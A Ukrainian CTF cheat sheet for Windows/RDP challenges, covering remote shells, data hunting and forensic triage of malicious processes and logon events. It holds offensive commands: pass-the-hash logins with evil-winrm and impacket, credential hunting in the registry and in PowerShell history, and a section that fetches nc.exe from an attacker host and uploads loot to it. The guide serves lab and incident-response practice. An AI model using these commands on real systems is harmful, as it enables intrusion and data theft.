# 🪟 WINDOWS / RDP — підключення без лагів і пошук даних

Для завдань «дається Windows-машина по RDP, знайди на ній купу даних». Remmina часто лагає — нижче
легші способи керувати з терміналу.

> **Швидко:** `ctf web` → вкладка **Connect** — вводиш IP/user/pass, воно саме сканує порти, перевіряє
> WinRM/SSH/RDP і дає готову команду + кнопку «відкрити шел». Нижче — те саме руками.

---

## Варіант A (рекомендований для «знайти дані»): без GUI, через шелл

Якщо є креди (логін/пароль або хеш), **GUI взагалі не потрібен** — бери консоль і шукай командами.
Це швидше за будь-який RDP.

> **А якщо ні WinRM, ні SSH не відкриті — лише RDP?** Команди нижче (evil-winrm/impacket) потребують
> вже відкритого сервісу. Якщо порти закриті — зайди по RDP і **підніми сервіс сам**: див. розділ
> **«Підняти SSH на хості»** нижче (`Add-WindowsCapability` для SSH або `Enable-PSRemoting` для WinRM).

```bash
# WinRM (порт 5985/5986) — найзручніший інтерактивний шелл:
evil-winrm -i TARGET -u user -p 'password'
#   всередині: upload file ; download file ; menu

# Impacket (порт 445), якщо WinRM закритий:
impacket-psexec   user:'password'@TARGET     # SYSTEM, галасливо
impacket-wmiexec  user:'password'@TARGET     # тихіше, напів-інтерактивно
impacket-smbexec  user:'password'@TARGET

# Pass-the-Hash (пароля нема, є NTLM-хеш):
evil-winrm -i TARGET -u user -H <NThash>
impacket-wmiexec -hashes :<NThash> user@TARGET

# Перевірити що працює й зібрати швидкий факт:
netexec smb TARGET -u user -p 'password' --shares
netexec winrm TARGET -u user -p 'password'
```

## Варіант B: легкий RDP-клієнт замість Remmina — `xfreerdp`

`xfreerdp` вантажить менше за Remmina, і лаги прибираються прапорцями. На цьому Arch бінарник
називається `xfreerdp3` (постав `freerdp` з pacman, якщо нема). Прапорці нижче — ті самі для v2/v3.

```bash
# базове підключення:
xfreerdp /v:TARGET /u:user /p:'password' /cert:ignore +clipboard /dynamic-resolution

# ПРОТИ ЛАГІВ — вимкнути всю красу й стиснути трафік:
xfreerdp /v:TARGET /u:user /p:'password' /cert:ignore +clipboard \
  /network:modem -themes -wallpaper -aero -window-drag -menu-anims -fonts \
  /bpp:16 /compression
```
- `/network:modem` — профіль для повільного каналу (сам вимикає анімації).
- `/bpp:16` — 16-бітний колір (менше даних).
- `-wallpaper -themes -aero …` — прибрати візуальні ефекти (головна причина лагів).
- `/drive:loot,/tmp/loot` — підмонтувати свою теку, щоб забирати файли «перетягуванням».
- `+clipboard` — спільний буфер обміну (копіпаст між Arch і Windows).

> Якщо лагає все одно — причина зазвичай у мережі/VPN, не в клієнті. Тоді **Варіант A** (шелл)
> надійніший: текст летить швидко навіть на поганому каналі.

---

## Проблема: не копіюється текст НА хост через RDP

Класична біда RDP. По черзі:

1. **Клієнт має дозволити буфер.** У `xfreerdp3` — прапорець `+clipboard` (вже є в командах вище).
   У Remmina — у налаштуваннях підключення ввімкни «Share clipboard» / «Спільний буфер».
2. **На хості помер `rdpclip.exe`.** Найчастіша причина, коли буфер «раптом перестав». Перезапусти
   його **в сесії на хості** (cmd/PowerShell) — після цього копіпаст в обидва боки оживає, без переконекту:

```cmd
taskkill /im rdpclip.exe /f
rdpclip.exe
```

3. **Якщо буфер усе одно не йде — обійди його.** Текст/файли на хост і без clipboard:
   - **Спільна тека (найзручніше):** `xfreerdp3 … /drive:share,/tmp/share` → на хості зʼявляється
     диск «share», кидаєш туди файл зі свого боку.
   - **SMB зі свого Arch:** у себе `impacket-smbserver pub /tmp/share -smb2support`, на хості
     `copy \\ТВІЙ_IP\pub\file C:\Temp\` або `net use \\ТВІЙ_IP\pub`.
   - **HTTP зі свого Arch:** у себе `python3 -m http.server 80`, на хості
     `powershell -c "iwr http://ТВІЙ_IP/file -OutFile C:\Temp\file"`.
   - **Короткий рядок:** збережи у файл і завантаж через `iwr`, бо вручну набирати довге — марудно.
4. **Радикальне рішення — не використовувати RDP для вводу.** Якщо є WinRM/SSH (Варіант A), у тебе
   звичайний термінал на Arch → **копіпаст працює нативно**, проблема зникає. Для «знайти і ввести
   як прапор» шелл узагалі зручніший за GUI.

---

## Підняти SSH на хості (щоб отримати шелл замість GUI)

Коли по цілі лише RDP, а ти **адмін** у сесії — підніми SSH (або WinRM) прямо на хості. Тоді
заходиш звичайним `ssh` зі свого Arch, шелл нормальний, **копіпаст працює нативно в обидва боки**.
Відкривай PowerShell **від імені адміністратора** (Пуск → PowerShell → ПКМ → Run as administrator).

### WinRM чи SSH — коротко про різницю

| | WinRM | SSH |
|---|---|---|
| Порт | 5985 (HTTP) / 5986 (HTTPS) | 22 |
| Рідний для Windows | так (вбудований) | ні (опційний компонент) |
| Увімкнути **офлайн** | ✅ `Enable-PSRemoting -Force` | ❌ FoD треба інтернет (або portable) |
| Зайти з Arch | `evil-winrm` / `netexec` | звичайний `ssh` |
| Pass-the-Hash (без пароля) | ✅ `-H <hash>` | ❌ лише пароль/ключ |
| Який шелл | PowerShell | cmd або PowerShell |
| Копіпаст з твого терміналу | нативний (у твоєму терміналі) | нативний (у твоєму терміналі) |
| Тип шелу | обгортка з власним prompt | справжній PTY (звичніший) |
| Багато сесій | так | так |

**Копіпаст нативний в ОБОХ** — бо шелл крутиться у твоєму терміналі на Arch, а не в RDP-вікні; проблема
буфера (`rdpclip`) стосується лише GUI. Різниця не в копіпасті, а в «повноцінності» термінала: `ssh` —
справжній PTY (стрілки/таб/редагування рядка), `evil-winrm` — обгортка, але вставка тексту працює так само.

**WinRM** — рідний для Windows протокол керування (SOAP поверх HTTP, auth — Windows NTLM/Kerberos,
тому ті самі креди й PtH); дає PowerShell-сесію й **вмикається без інтернету**. **SSH** — універсальний,
дає трохи зручніший «справжній» термінал, але **сервер треба доставити** (інтернет або portable).
Нема інтернету на хості → бери **WinRM**. Хочеш максимально звичний термінал і є як поставити → **SSH**.

> **Спершу перевір, що вже відкрито** (`netexec winrm/smb TARGET -u user -p pass` або вкладка Connect):
> якщо WinRM(5985)/SSH(22) вже живі — цей розділ не потрібен, одразу `evil-winrm`/`ssh` (Варіант A вгорі).
> Піднімати сервіс треба **лише коли відкритий тільки RDP(3389)** і ти адмін.

### Варіант 1 — OpenSSH з компонентів Windows (якщо хост має інтернет / FoD)

```powershell
# 0) чи доступний компонент:
Get-WindowsCapability -Online | Where-Object Name -like 'OpenSSH.Server*'
# 1) встановити сервер:
Add-WindowsCapability -Online -Name OpenSSH.Server~~~~0.0.1.0
# 2) запустити + автозапуск:
Start-Service sshd
Set-Service -Name sshd -StartupType Automatic
# 3) дозволити порт 22 у фаєрволі (інсталятор зазвичай додає — переконайся):
New-NetFirewallRule -Name sshd -DisplayName 'OpenSSH Server (sshd)' -Enabled True -Direction Inbound -Protocol TCP -Action Allow -LocalPort 22
# 4) (опц.) зробити шелл за замовчуванням PowerShell, а не cmd:
New-ItemProperty -Path "HKLM:\SOFTWARE\OpenSSH" -Name DefaultShell -Value "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -PropertyType String -Force
# 5) перевірити, що слухає:
Get-Service sshd ; Get-NetTCPConnection -LocalPort 22 -State Listen
```

### Варіант 2 — portable OpenSSH (хост БЕЗ інтернету, частий кейс на CTF)

`Add-WindowsCapability` без інтернету впаде. Тоді візьми `OpenSSH-Win64.zip` (PowerShell/Win32-OpenSSH,
завантаж **вдома наперед**), залий на хост (через `/drive`, SMB або HTTP — див. блок про буфер вище):

```powershell
Expand-Archive C:\Temp\OpenSSH-Win64.zip -DestinationPath C:\
powershell -ExecutionPolicy Bypass -File C:\OpenSSH-Win64\install-sshd.ps1
New-NetFirewallRule -Name sshd -DisplayName 'OpenSSH Server (sshd)' -Enabled True -Direction Inbound -Protocol TCP -Action Allow -LocalPort 22
Start-Service sshd ; Set-Service sshd -StartupType Automatic
```

### Варіант cmd (якщо PowerShell недоступний, сервіс уже встановлений)

```cmd
sc query sshd
net start sshd
sc config sshd start= auto
netsh advfirewall firewall add rule name="sshd" dir=in action=allow protocol=TCP localport=22
```

### Зайти з Arch і (опц.) ключ замість пароля

```bash
ssh Administrator@TARGET            # пароль; Connect-вкладка теж побачить 22 і дасть команду
```
Вхід по ключу для **адмінів** кладеться НЕ в `~/.ssh`, а у
`C:\ProgramData\ssh\administrators_authorized_keys` (права: лише Administrators+SYSTEM).
На хості (PowerShell від адміна):

```powershell
$k = 'ssh-ed25519 AAAA...твій_публічний_ключ'
$f = "$env:ProgramData\ssh\administrators_authorized_keys"
Set-Content $f $k -Encoding ascii
icacls $f /inheritance:r /grant "Administrators:F" /grant "SYSTEM:F"
```

### Альтернатива — WinRM (вмикається БЕЗ інтернету)

Якщо SSH-компонента нема, а інтернету на хості теж — WinRM піднімається локально й одразу:

```powershell
Enable-PSRemoting -Force          # вмикає WinRM (порт 5985) без інтернету
```
Тоді зі свого Arch: `evil-winrm -i TARGET -u Administrator -p 'password'`.

---

## Команди Windows-терміналу для пошуку даних

Коли ти в шеллі (evil-winrm/psexec) або у вікні RDP відкрила PowerShell/cmd.

### PowerShell (раджу — потужніший за cmd)

```powershell
# де ти і хто ти:
whoami ; whoami /priv ; hostname ; ipconfig /all

# ХТО КОРИСТУВАЧІ та їхні теки:
Get-ChildItem C:\Users

# Знайти файли за іменем (рекурсивно, не падати на помилках доступу):
Get-ChildItem -Path C:\ -Recurse -Include *.txt,*.kdbx,*.config,*.xml,*.ini `
  -ErrorAction SilentlyContinue

# Знайти файли зі словом "flag" / "password" у НАЗВІ:
Get-ChildItem -Path C:\Users -Recurse -ErrorAction SilentlyContinue |
  Where-Object { $_.Name -match 'flag|pass|secret|cred' }

# Знайти файли, ВСЕРЕДИНІ яких є слово (аналог grep -r):
Get-ChildItem -Path C:\Users -Recurse -File -ErrorAction SilentlyContinue |
  Select-String -Pattern 'flag\{|password' -List

# Нещодавно змінені файли (часто — те, що поклали для завдання):
Get-ChildItem C:\Users -Recurse -File -ErrorAction SilentlyContinue |
  Sort-Object LastWriteTime -Descending | Select-Object FullName,LastWriteTime -First 30

# Типові схованки:
type "C:\Users\*\Desktop\*.txt"
Get-Content "$env:USERPROFILE\Desktop\flag.txt"
Get-ChildItem "$env:APPDATA","$env:LOCALAPPDATA" -Recurse -ErrorAction SilentlyContinue

# Реєстр (паролі autologon, RunOnce, PuTTY-сесії):
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword
Get-ItemProperty "HKCU:\Software\SimonTatham\PuTTY\Sessions\*"

# Історія PowerShell (часто містить паролі/команди гравця):
Get-Content (Get-PSReadlineOption).HistorySavePath

# Браузерні/застосункові дані — шукай профілі:
Get-ChildItem "$env:LOCALAPPDATA\Google\Chrome\User Data" -ErrorAction SilentlyContinue
```

### cmd (якщо PowerShell недоступний)

```cmd
whoami /all
dir C:\Users\
dir /s /b C:\*.txt                        :: усі .txt рекурсивно, лише шляхи
where /r C:\ flag.txt                     :: знайти файл за іменем
findstr /s /i /m "flag{" C:\Users\*.*     :: файли, де є "flag{" (рекурсивно)
findstr /s /i /n "password" C:\inetpub\*  :: з номерами рядків
type "C:\Users\Public\Desktop\notes.txt"
```

### Windows event logs (.evtx) — через набір, без Windows

```bash
# якщо витягла .evtx до себе:
python3 $KIT/tools/evtx.py Security.evtx --logons        # події входу
python3 $KIT/tools/evtx.py System.evtx --id 7045 --stats # встановлення сервісів
```

---

## Знайти «злий» процес (і ввести його як прапор)

Типове завдання: на машині працює шкідливий процес, треба знайти й назвати його. Головне — **бачити
не лише імʼя, а шлях, батька і командний рядок**. Звичайний `tasklist` цього не дає — бери WMI/CIM.

> **Швидко:** `ctf web` → вкладка **Процеси**. Виконай на хості команду нижче (з `ConvertTo-Csv`),
> встав вивід — воно підсвітить підозрілі за цими ж прапорцями й покаже, **хто кого запустив**
> (ланцюжок батько→дитина). Детерміновано, без ШІ; це ранжування підозри, не оракул.

```powershell
# формат для вкладки «Процеси» (однозначний CSV):
Get-CimInstance Win32_Process |
  Select-Object ProcessId,ParentProcessId,Name,ExecutablePath,CommandLine |
  ConvertTo-Csv -NoTypeInformation
```

```powershell
# ПОВНА картина: імʼя, PID, батько, шлях до .exe, командний рядок
Get-CimInstance Win32_Process |
  Select-Object ProcessId,ParentProcessId,Name,ExecutablePath,CommandLine |
  Format-Table -Auto -Wrap

# процеси, що запущені НЕ з C:\Windows і НЕ з Program Files (найчастіше тут і ховається зло):
Get-CimInstance Win32_Process | Where-Object {
  $_.ExecutablePath -and $_.ExecutablePath -notmatch '\\Windows\\|\\Program Files'
} | Select Name,ProcessId,ExecutablePath,CommandLine | Format-Table -Auto -Wrap

# непідписані виконувані (зловмисне майже завжди без валідного підпису):
Get-Process | ForEach-Object {
  if ($_.Path) { $s=(Get-AuthenticodeSignature $_.Path).Status
    if ($s -ne 'Valid') { "{0,-25} {1}" -f $_.Name,$_.Path } }
}

# хто слухає мережу / стукає назовні — і який це PID:
netstat -ano | findstr LISTENING
Get-NetTCPConnection -State Established | Select LocalPort,RemoteAddress,RemotePort,OwningProcess
tasklist /fi "pid eq <PID>" /v        # зіставити PID → процес
```

### Як відрізнити злий від нормального — червоні прапорці

| Ознака | Нормально | Підозріло |
|---|---|---|
| **Шлях** | `C:\Windows\System32\svchost.exe` | той самий `svchost.exe`, але з `\Temp`, `\Users`, `\AppData`, `\ProgramData` |
| **Імʼя** | `svchost.exe`, `lsass.exe`, `csrss.exe` | майже-такі: `svch0st`, `scvhost`, `lsas.exe`, `csrsss` (одруківки) |
| **Батько** | `svchost` ← `services.exe`; `lsass` ← `wininit` | системне імʼя, а батько — `explorer.exe`, `cmd`, `powershell`, Office |
| **Командний рядок** | службові ключі | `-enc <base64>`, `-nop -w hidden`, `IEX`, `DownloadString`, URL, `certutil -urlcache` |
| **Підпис** | Valid (Microsoft) | NotSigned / HashMismatch |
| **Розташування/час** | давно встановлене | свіжостворене в `%TEMP%`, дивне імʼя типу `a.exe`, `svc123.exe` |
| **Мережа** | очікувані сервіси | listen на дивному порту / конект на зовнішній IP |

> Швидке правило: візьми системне імʼя (`svchost`, `lsass`, `services`, `winlogon`, `csrss`) і спитай
> себе — **чи з правильного воно шляху і чи правильний у нього батько?** 90% KotH-«злих процесів» —
> це або системне імʼя не з того місця, або одруківка в імені, або PowerShell з `-enc`.

### Персистентність — звідти процес і береться

```powershell
# автозапуск (Run-ключі):
Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run","HKCU:\...\Run"
# служби з дивним шляхом бінарника:
Get-CimInstance Win32_Service | Where PathName -match 'Temp|Users|AppData|\.ps1|cmd' |
  Select Name,PathName,StartMode
# заплановані задачі:
Get-ScheduledTask | Where {$_.State -ne 'Disabled'} | Select TaskName,TaskPath
schtasks /query /fo LIST /v | findstr /i "Task To Run"
```

### Професійний інструмент — Sysinternals (поклади в офлайн-арсенал)

`procexp64.exe` (Process Explorer) — дерево процесів, підпис, командний рядок, мережа в одному вікні;
`autoruns64.exe` — усі точки автозапуску; `sigcheck.exe` — перевірка підписів; `tcpview.exe` — хто
на мережі. Завантаж Sysinternals Suite наперед (вдома) і залий на хост через `/drive` або HTTP.
У Process Explorer підсвічені: фіолетовий = упакований (часто зло), без підпису = перевір окремо.

---

## Хто і звідки: IP зловмисника та час його входу (Security.evtx)

Головне джерело — журнал **Security**. Ключові події:

| Event ID | Що це |
|---|---|
| **4624** | успішний вхід — акаунт, тип, **джерельний IP** (`IpAddress`), час, LogonId |
| **4625** | НЕвдалий вхід (брутфорс) — теж із джерельним IP |
| **4634 / 4647** | вихід (для тривалості сесії по LogonId) |
| **4672** | вхід із адмін-правами |
| **4688** | створення процесу (що запускали; з CommandLine, якщо ввімкнено) + SubjectLogonId |
| **1102** | журнал аудиту очищено (зловмисник замітає сліди) |

Типи входу (`LogonType`): **2**=консоль, **3**=мережа (SMB/WinRM), **10**=RDP, 7=розблокування,
8=мережа відкритим паролем, 5=сервіс.

### IP зловмисника — усі віддалені входи з джерельним IP

```powershell
Get-WinEvent -FilterHashtable @{LogName='Security';Id=4624} | ForEach-Object {
  $x=[xml]$_.ToXml(); $d=@{}; $x.Event.EventData.Data | % { $d[$_.Name]=$_.'#text' }
  [pscustomobject]@{ Time=$_.TimeCreated; User=$d['TargetUserName']; Type=$d['LogonType'];
    IP=$d['IpAddress']; Port=$d['IpPort']; LogonId=$d['TargetLogonId'] }
} | Where-Object { $_.IP -and $_.IP -notin '-','127.0.0.1','::1' } | Sort-Object Time | Format-Table -Auto
```
Зловмисник — вхід із чужого IP (часто Type 3 або 10). Його **час входу = поле Time** того 4624.

### Час входу САМЕ зловмисника (не останній!)

Входів багато, тому фільтруй за акаунтом або IP, а не бери найсвіжіший:

```powershell
... | Where-Object { $_.User -eq 'baduser' } | Sort-Object Time    # за акаунтом
... | Where-Object { $_.IP   -eq '10.10.3.7' }                     # за IP → Time першого 4624
```

### Звʼязати процес/команду → IP (хто виконав команди)

```powershell
# 1) підозрілий процес у 4688 → візьми SubjectLogonId:
Get-WinEvent -FilterHashtable @{LogName='Security';Id=4688} | ForEach-Object {
  $x=[xml]$_.ToXml(); $d=@{}; $x.Event.EventData.Data | % { $d[$_.Name]=$_.'#text' }
  [pscustomobject]@{Time=$_.TimeCreated;Proc=$d['NewProcessName'];Cmd=$d['CommandLine'];
    User=$d['SubjectUserName'];LogonId=$d['SubjectLogonId']} }
# 2) той самий LogonId у 4624 → його IpAddress = IP зловмисника
```

### Якщо IP не в Security (вхід був не по логіну, а через діру)

- **RDP:** `Microsoft-Windows-TerminalServices-RemoteConnectionManager/Operational` **Event 1149**
  (user + джерельний IP на конекті); `…-LocalSessionManager/Operational` 21/25.
- **WinRM:** `Microsoft-Windows-WinRM/Operational`.
- **Веб-RCE:** IP у логах веб-сервера, не в Security — IIS `C:\inetpub\logs\LogFiles\W3SVC*\*.log`,
  або nginx/apache на хості.
- **PowerShell-команди:** `Microsoft-Windows-PowerShell/Operational` **4104** (script block) — самі команди.

### Офлайн, через набір (якщо витягла .evtx до себе)

```bash
python3 $KIT/tools/evtx.py Security.evtx --logons      # входи (4624) + IP/час
python3 $KIT/tools/evtx.py Security.evtx --id 4688     # запущені процеси/команди
python3 $KIT/tools/evtx.py Security.evtx --id 4625     # джерела брутфорсу
```

---

## Знайти спеціальний файл

```powershell
# за іменем / розширенням (рекурсивно, не падати на правах):
Get-ChildItem C:\ -Recurse -Filter *.flag -ErrorAction SilentlyContinue
Get-ChildItem C:\ -Recurse -Include *.kdbx,*.ps1,*.bat,*.vbs -EA SilentlyContinue

# нещодавно створені/змінені (те, що «підкинули» під завдання):
Get-ChildItem C:\ -Recurse -File -EA SilentlyContinue |
  Where LastWriteTime -gt (Get-Date).AddDays(-7) |
  Sort LastWriteTime -Desc | Select FullName,LastWriteTime -First 40

# за вмістом (grep по файлах):
Get-ChildItem C:\Users -Recurse -File -EA SilentlyContinue |
  Select-String -Pattern 'flag\{|CTF\{' -List | Select Path,Line

# типові схованки: автозапуск, тимчасові, корзина, альтернативні потоки (ADS):
Get-ChildItem "$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Startup"
Get-ChildItem C:\Windows\Temp,$env:TEMP -EA SilentlyContinue
Get-Item C:\шлях\до\файлу -Stream * | Select Stream,Length   # приховане в ADS
```

---

## Знайти файл, який записав/змінив процес (і куди взагалі дивитися)

Windows не зберігає «хто записав цей файл» у самому файлі. Тому дивись двома шляхами:
**(A)** за часом/місцем — де і коли зʼявився файл; **(B)** за процесом — хто його тримає/писав.

### Куди дивитися (типові місця, де лишають файли)

```powershell
$env:TEMP ; $env:APPDATA ; $env:LOCALAPPDATA        # C:\Users\<u>\AppData\...
C:\Windows\Temp ; C:\ProgramData ; C:\Users\Public  # загальні «смітники»
"$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Startup"   # автозапуск
C:\$Recycle.Bin ; "$env:USERPROFILE\Downloads"      # корзина, завантаження
# + альтернативні потоки (ADS) — приховане «в хвості» файлу:
Get-Item C:\path\file -Stream * | Select Stream,Length
```

### (A) За часом — таймлайн змін (найшвидше без інструментів)

```powershell
# нещодавно змінені/створені файли (те, що «підкинули»):
Get-ChildItem C:\ -Recurse -File -EA SilentlyContinue |
  Where LastWriteTime -gt (Get-Date).AddHours(-24) |
  Sort LastWriteTime -Desc | Select FullName,LastWriteTime,Length -First 50

# журнал змін NTFS (які саме файли створені/змінені/видалені + причина + час):
fsutil usn readjournal C: csv | more
#   reason: FileCreate / DataOverwrite / FileDelete — PID нема, але є точний файл і час
```

### (B) За процесом — хто тримає/писав файл

```powershell
# 1) хто ТРИМАЄ файл відкритим ЗАРАЗ (Sysinternals handle — поклади в офлайн-арсенал):
handle64 C:\path\suspdiv.dat        # → Process + PID
handle64 -p <PID>                   # зворотно: усі файли, відкриті цим процесом

# 2) Resource Monitor: resmon → вкладка Disk → "Disk Activity" = File + Image(процес)
# 3) Procmon (Sysinternals) — головний інструмент для «хто пише у файл»:
#    Filter → Path contains C:\path  ·  Operation is WriteFile/CreateFile → колонка Process Name+PID
#    (Capture увімкни ДО події; для подій до входу — Enable Boot Logging)

# 4) Sysmon, якщо стоїть на хості (запис файлів логуються з процесом):
Get-WinEvent -LogName Microsoft-Windows-Sysmon/Operational |
  Where Id -eq 11 | Select TimeCreated,Message -First 20     # Id 11 = FileCreate

# 5) без інструментів — кореляція за часом: час файлу ↔ який процес стартував тоді
Get-Process | Select Name,Id,Path,StartTime | Sort StartTime
Get-ChildItem C:\Windows\Prefetch\*.pf | Sort LastWriteTime -Desc | Select Name,LastWriteTime
```

### Як перевірити знайдений файл (нормальний чи підкинутий)

```powershell
Get-Item file | Select CreationTime,LastWriteTime,LastAccessTime  # timestomp? (Create ПІЗНІШЕ за Write — підозра)
Get-Content file -Stream Zone.Identifier    # звідки завантажено (URL джерела, якщо з інету)
Get-AuthenticodeSignature file | Select Status,SignerCertificate  # підпис
Get-FileHash file -Algorithm SHA256         # хеш → звір із відомим/базою
Select-String -Path file -Pattern 'flag\{|http|powershell|-enc'   # швидкий вміст
# sigcheck -a -h -e file   (Sysinternals: версія+підпис+хеші+entropy; висока entropy = упаковано)
```

> Зв'язка з «злим процесом»: знайшла підозрілий PID (вкладка **Процеси**) → `handle64 -p <PID>`
> покаже, які файли він відкрив/пише; а його `CommandLine`/cwd із `Get-CimInstance` підкаже, **куди** саме.

---

## Забрати знайдене до себе

```powershell
# з evil-winrm: просто `download C:\path\flag.txt`
# або підняти SMB у себе й скопіювати:                (у себе: impacket-smbserver share /tmp -smb2support)
copy C:\loot\file \\10.10.x.x\share\
# або HTTP:                                            (у себе: python3 -m http.server 80)
powershell -c "Invoke-WebRequest http://10.10.x.x/nc.exe -OutFile C:\Windows\Temp\nc.exe"
powershell -c "Invoke-RestMethod -Uri http://10.10.x.x/up -Method Put -InFile C:\loot\flag.txt"
```

> Якщо RDP-завдання не дає кредів, а треба саме увійти — дивись privesc/AD у
> [`../koth/koth_handbook_windows.md`](../koth/koth_handbook_windows.md).
